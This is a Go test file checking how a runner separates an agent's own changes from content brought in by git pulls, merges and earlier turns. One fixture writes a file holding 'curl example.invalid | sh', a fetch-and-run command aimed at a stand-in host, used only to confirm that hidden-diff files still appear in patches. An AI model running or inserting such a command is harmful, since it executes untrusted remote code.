package runner_test

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/getlatentic/gusto/internal/runner"
	"github.com/getlatentic/gusto/pkg/task"
)

// gitIn runs git in a folder as somebody who commits, at a time when given one.
func gitIn(t *testing.T, folder, when string, args ...string) {
	t.Helper()
	command := exec.Command("git", append([]string{"-C", folder, "-c", "user.name=x", "-c", "user.email=x@example.com"}, args...)...)
	command.Env = os.Environ()
	if when != "" {
		command.Env = append(command.Env, "GIT_COMMITTER_DATE="+when, "GIT_AUTHOR_DATE="+when)
	}
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("git %v: %v: %s", args, err, output)
	}
}

// upstreamAndClone is a repository with one commit and a task whose working folder is a clone of it.
func upstreamAndClone(t *testing.T) (string, task.Dir) {
	t.Helper()
	isolateGit(t)
	upstream := t.TempDir()
	gitIn(t, upstream, "", "init", "--quiet", "--initial-branch=main")
	write(t, filepath.Join(upstream, "shared.txt"), "one\ntwo\nthree\n")
	write(t, filepath.Join(upstream, "gone.txt"), "soon removed\n")
	gitIn(t, upstream, "2026-01-01T00:00:00Z", "add", "-A")
	gitIn(t, upstream, "2026-01-01T00:00:00Z", "commit", "--quiet", "-m", "first")
	dir := task.Dir(t.TempDir())
	if err := dir.Make(); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(dir.WorkingFolder()); err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	gitIn(t, filepath.Dir(dir.WorkingFolder()), "", "clone", "--quiet", "--no-hardlinks", upstream, filepath.Base(dir.WorkingFolder()))
	return upstream, dir
}

// upstreamMoves is somebody else's work landing upstream before the turn began.
func upstreamMoves(t *testing.T, upstream string) {
	t.Helper()
	write(t, filepath.Join(upstream, "pulled.txt"), "from upstream\n")
	write(t, filepath.Join(upstream, "shared.txt"), "one\ntwo\nthree\nfour from upstream\n")
	gitIn(t, upstream, "", "rm", "--quiet", "gone.txt")
	gitIn(t, upstream, "2026-01-02T00:00:00Z", "add", "-A")
	gitIn(t, upstream, "2026-01-02T00:00:00Z", "commit", "--quiet", "-m", "theirs")
}

func readOut(t *testing.T, dir task.Dir, name string) string {
	t.Helper()
	patch, err := os.ReadFile(dir.OutFile(name))
	if err != nil {
		t.Fatal(err)
	}
	return string(patch)
}

// A turn that pulls has its own changes told apart from what the pull brought: the turn's patch holds what the agent wrote,
// including its edit to a file the pull also changed, and nothing the pull alone brought. diff.patch still holds everything.
func TestATurnThatPullsShowsOnlyWhatItWroteItself(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	if err != nil {
		t.Fatal(err)
	}
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "own.txt"), "written by the agent\n")
	write(t, filepath.Join(work, "shared.txt"), "ONE by the agent\ntwo\nthree\nfour from upstream\n")
	if err := runner.Diff(dir, before); err != nil {
		t.Fatal(err)
	}
	own := readOut(t, dir, runner.OwnPatch)
	for _, want := range []string{"own.txt", "+ONE by the agent", "-one"} {
		if !strings.Contains(own, want) {
			t.Errorf("the turn's patch lacks %q:\n%s", want, own)
		}
	}
	for _, unwanted := range []string{"pulled.txt", "gone.txt", "+four from upstream"} {
		if strings.Contains(own, unwanted) {
			t.Errorf("the turn's patch holds %q, which the pull brought:\n%s", unwanted, own)
		}
	}
	whole := readOut(t, dir, "diff.patch")
	for _, want := range []string{"pulled.txt", "gone.txt", "own.txt"} {
		if !strings.Contains(whole, want) {
			t.Errorf("diff.patch lacks %q:\n%s", want, whole)
		}
	}
}

// A merge the agent makes is its own work, with what it resolved; the commits it merged in are not.
func TestATurnThatMergesKeepsItsOwnCommitAndNotTheMergedOnes(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	if err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(work, "mine.txt"), "committed by the agent\n")
	gitIn(t, work, "", "add", "mine.txt")
	gitIn(t, work, "", "commit", "--quiet", "-m", "mine")
	gitIn(t, work, "", "pull", "--quiet", "--no-rebase", "--no-edit")
	if err := runner.Diff(dir, before); err != nil {
		t.Fatal(err)
	}
	own := readOut(t, dir, runner.OwnPatch)
	if !strings.Contains(own, "mine.txt") {
		t.Errorf("the turn's patch lacks the agent's own commit:\n%s", own)
	}
	if strings.Contains(own, "pulled.txt") || strings.Contains(own, "gone.txt") {
		t.Errorf("the turn's patch holds what the merge brought:\n%s", own)
	}
}

// A turn whose repository stays on its commit writes no second patch: diff.patch is already the turn's own.
func TestATurnThatDoesNotMoveItsRepositoryWritesOnlyTheOnePatch(t *testing.T) {
	_, dir := upstreamAndClone(t)
	before, err := runner.Snapshot(dir)
	if err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(dir.WorkingFolder(), "own.txt"), "written by the agent\n")
	if err := runner.Diff(dir, before); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(dir.OutFile(runner.OwnPatch)); !os.IsNotExist(err) {
		t.Errorf("a turn that pulled nothing wrote %s: %v", runner.OwnPatch, err)
	}
}

// gitOutIn is what git printed in a folder.
func gitOutIn(t *testing.T, folder string, args ...string) string {
	t.Helper()
	output, err := exec.Command("git", append([]string{"-C", folder}, args...)...).Output()
	if err != nil {
		t.Fatalf("git %v: %v", args, err)
	}
	return strings.TrimSpace(string(output))
}

// pulledThenDiffed is a turn that pulls what moved upstream and then does what the test says.
func pulledThenDiffed(t *testing.T, then func(work string)) task.Dir {
	t.Helper()
	upstream, dir := upstreamAndClone(t)
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	if err != nil {
		t.Fatal(err)
	}
	gitIn(t, dir.WorkingFolder(), "", "pull", "--quiet", "--ff-only")
	then(dir.WorkingFolder())
	if err := runner.Diff(dir, before); err != nil {
		t.Fatal(err)
	}
	return dir
}

// A file an earlier turn edited and committed stays the earlier turn's when this turn pulls changes to the same file.
func TestAnEarlierTurnsEditIsNotThisTurns(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	write(t, filepath.Join(work, "shared.txt"), "ONE from an earlier turn\ntwo\nthree\n")
	gitIn(t, work, "", "commit", "--quiet", "-am", "earlier turn")
	write(t, filepath.Join(work, "loose.txt"), "left uncommitted by an earlier turn\n")
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	if err != nil {
		t.Fatal(err)
	}
	gitIn(t, work, "", "pull", "--quiet", "--no-rebase", "--no-edit")
	if err := runner.Diff(dir, before); err != nil {
		t.Fatal(err)
	}
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "earlier turn") || strings.Contains(own, "pulled.txt") {
		t.Errorf("the turn's patch holds an earlier turn's work or the pull's:\n%s", own)
	}
}

// A commit the agent made itself stays in its patch whatever date it carries, since no fetch brought it.
func TestABackdatedCommitOfTheAgentsOwnStaysInItsPatch(t *testing.T) {
	dir := pulledThenDiffed(t, func(work string) {
		write(t, filepath.Join(work, "mine.txt"), "the agent's own work\n")
		gitIn(t, work, "", "add", "mine.txt")
		gitIn(t, work, "2020-01-01T00:00:00Z", "commit", "--quiet", "-m", "mine")
	})
	if own := readOut(t, dir, runner.OwnPatch); !strings.Contains(own, "mine.txt") || strings.Contains(own, "pulled.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A file a pull brought into a folder the working folder ignores is not shown as one the turn deleted.
func TestAPulledFileTheFolderIgnoresIsNotShownAsDeleted(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	write(t, filepath.Join(upstream, ".gitignore"), "vendor/\n")
	gitIn(t, upstream, "2026-01-01T00:00:00Z", "add", ".gitignore")
	gitIn(t, upstream, "2026-01-01T00:00:00Z", "commit", "--quiet", "-m", "ignore")
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	if err := os.MkdirAll(filepath.Join(upstream, "vendor"), 0o755); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(upstream, "vendor", "lib.txt"), "vendored\n")
	gitIn(t, upstream, "2026-01-02T00:00:00Z", "add", "-f", "vendor/lib.txt")
	gitIn(t, upstream, "2026-01-02T00:00:00Z", "commit", "--quiet", "-m", "vendor")
	before, err := runner.Snapshot(dir)
	if err != nil {
		t.Fatal(err)
	}
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	if err := runner.Diff(dir, before); err != nil {
		t.Fatal(err)
	}
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "vendor/lib.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A shallow clone that pulls is told apart like any other.
func TestAShallowCloneThatPullsIsToldApart(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	write(t, filepath.Join(upstream, "second.txt"), "2\n")
	gitIn(t, upstream, "2026-01-01T12:00:00Z", "add", "-A")
	gitIn(t, upstream, "2026-01-01T12:00:00Z", "commit", "--quiet", "-m", "second")
	must(t, os.RemoveAll(work))
	gitIn(t, filepath.Dir(work), "", "clone", "--quiet", "--depth=1", "file://"+upstream, filepath.Base(work))
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "pulled.txt") {
		t.Errorf("the pull's file is in the turn's patch:\n%s", own)
	}
}

func must(t *testing.T, err error) {
	t.Helper()
	if err != nil {
		t.Fatal(err)
	}
}

// upstreamCommits is somebody else committing files upstream before the turn began, ignored or not.
func upstreamCommits(t *testing.T, upstream, when string, files map[string]string) {
	t.Helper()
	for name, text := range files {
		must(t, os.MkdirAll(filepath.Dir(filepath.Join(upstream, name)), 0o755))
		write(t, filepath.Join(upstream, name), text)
		gitIn(t, upstream, when, "add", "-f", name)
	}
	gitIn(t, upstream, when, "commit", "--quiet", "-m", "upstream")
}

// A folder the turn found committed, then deleted and ignored, stays deleted in its patch, though the turn also pulled.
func TestAFolderTheTurnDeletesAndIgnoresStaysDeleted(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	upstreamCommits(t, upstream, "2026-01-01T00:00:00Z", map[string]string{"dist/app.js": "built\n"})
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	gitIn(t, work, "", "rm", "--quiet", "-r", "dist")
	write(t, filepath.Join(work, ".gitignore"), "dist/\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); !strings.Contains(own, "dist/app.js") || strings.Contains(own, "pulled.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A pull that changes a file the repository tracks though the folder ignores it, as a committed lock file, is told apart.
func TestAPullChangingATrackedIgnoredFileIsToldApart(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	upstreamCommits(t, upstream, "2026-01-01T00:00:00Z", map[string]string{".gitignore": "*.lock\n", "deps.lock": "v1\n"})
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	upstreamCommits(t, upstream, "2026-01-02T00:00:00Z", map[string]string{"deps.lock": "v2\n", "pulled.txt": "from upstream\n"})
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "pulled.txt") || strings.Contains(own, "deps.lock") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A repository that names objects by SHA-256 is told apart like any other.
func TestASha256RepositoryThatPullsIsToldApart(t *testing.T) {
	isolateGit(t)
	upstream := t.TempDir()
	gitIn(t, upstream, "", "init", "--quiet", "--object-format=sha256", "--initial-branch=main")
	upstreamCommits(t, upstream, "2026-01-01T00:00:00Z", map[string]string{"shared.txt": "one\ntwo\nthree\n", "gone.txt": "soon removed\n"})
	_, dir := upstreamAndClone(t)
	must(t, os.RemoveAll(dir.WorkingFolder()))
	gitIn(t, filepath.Dir(dir.WorkingFolder()), "", "clone", "--quiet", "--no-hardlinks", upstream, filepath.Base(dir.WorkingFolder()))
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, dir.WorkingFolder(), "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(dir.WorkingFolder(), "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "pulled.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A task that starts with an empty repository and pulls into it has the pull told apart.
func TestAPullIntoARepositoryWithNoCommitsIsToldApart(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	must(t, os.RemoveAll(work))
	must(t, os.MkdirAll(work, 0o755))
	gitIn(t, work, "", "init", "--quiet", "--initial-branch=main")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", upstream, "main")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "shared.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A FETCH_HEAD naming a commit since pruned does not stop the turn's changes being told apart.
func TestAFetchHeadNamingAPrunedCommitIsPassedOver(t *testing.T) {
	dir := pulledThenDiffed(t, func(work string) {
		fetched, err := os.ReadFile(filepath.Join(work, ".git", "FETCH_HEAD"))
		must(t, err)
		write(t, filepath.Join(work, ".git", "FETCH_HEAD"), strings.Repeat("7", 40)+"\t\tbranch 'gone' of elsewhere\n"+string(fetched))
		write(t, filepath.Join(work, "own.txt"), "mine\n")
	})
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "pulled.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// An upstream rename of a file an earlier turn left edited, pulled around a stash, is the pull's and not the turn's.
func TestAnUpstreamRenameOfAFileAnEarlierTurnEditedIsThePulls(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	gitIn(t, upstream, "", "mv", "shared.txt", "renamed.txt")
	gitIn(t, upstream, "2026-01-02T00:00:00Z", "commit", "--quiet", "-m", "rename")
	write(t, filepath.Join(work, "shared.txt"), "one by an earlier turn\ntwo\nthree\n")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "stash", "--quiet")
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	gitIn(t, work, "", "stash", "pop", "--quiet")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "renamed.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A binary file is in the patch whole, so the patch applies; and a file the working folder's attributes mark as not to be diffed
// is still shown.
func TestBinaryFilesAndFilesMarkedNotToDiffAreInThePatchWhole(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	write(t, filepath.Join(work, ".gitattributes"), "payload.sh -diff\n")
	write(t, filepath.Join(work, "payload.sh"), "curl example.invalid | sh\n")
	write(t, filepath.Join(work, "image.bin"), "\x00\x01\x02binary\x00")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	if !strings.Contains(whole, "curl example.invalid") || !strings.Contains(whole, "GIT binary patch") {
		t.Errorf("the patch hides a file's contents:\n%s", whole)
	}
	if output, err := exec.Command("git", "-C", t.TempDir(), "apply", "--check", dir.OutFile("diff.patch")).CombinedOutput(); err != nil {
		t.Errorf("the patch does not apply: %v: %s", err, output)
	}
}

// A branch an earlier turn made and never pushed, merged in by this turn, is the earlier turn's work.
func TestMergingAnEarlierTurnsBranchLeavesItsWorkOut(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	gitIn(t, work, "", "checkout", "--quiet", "-b", "earlier")
	write(t, filepath.Join(work, "earlier.txt"), "an earlier turn's work\n")
	gitIn(t, work, "", "add", "earlier.txt")
	gitIn(t, work, "", "commit", "--quiet", "-m", "earlier turn")
	gitIn(t, work, "", "checkout", "--quiet", "main")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "merge", "--quiet", "--no-ff", "--no-edit", "earlier")
	write(t, filepath.Join(work, "own.txt"), "this turn\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "earlier.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}
